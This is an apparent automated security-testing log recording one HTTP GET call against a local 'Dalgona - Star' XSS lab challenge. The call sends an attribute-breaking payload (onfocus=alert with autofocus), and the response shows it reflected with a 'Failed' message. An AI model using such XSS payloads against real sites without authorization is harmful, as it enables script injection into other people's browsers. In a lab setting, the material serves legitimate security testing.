# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: probe_xss_attribute_context_by
- **Call ID**: 3EL4vua11isf5iZOgbUEkOMrk8x

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: XSS
method: GET
query-params: name=" onfocus=alert('XSS') autofocus="
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32787/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32787/page)
[info] request packet (230 bytes):
GET /page?name=%22+onfocus%3Dalert%28%27XSS%27%29+autofocus%3D%22 HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32787 is open
[info] dns: 257ns, connect: 256.412µs, server: 153.326652ms, total: 154.673613ms
[info] response: HTTP/1.0 200 OK (body size: 942)
[info] request packet [size:230] saved to /home/djx/yakit-projects/temp/http-request-2729645000.txt
[info] response packet [size:1097] saved to /home/djx/yakit-projects/temp/http-response-3736659813.txt
[info] response packet (1097 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:05:49 GMT
Content-Length: 942


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    " onfocus=alert('XSS') autofocus="
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: XSS
[info] keyword match:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     " onfocus=alert('XSS') autofocus="
                                             ^~~~            
  25 |                 </form>
  26 |             </div>
  27 |         </div>

``````````

## STDERR

(empty)
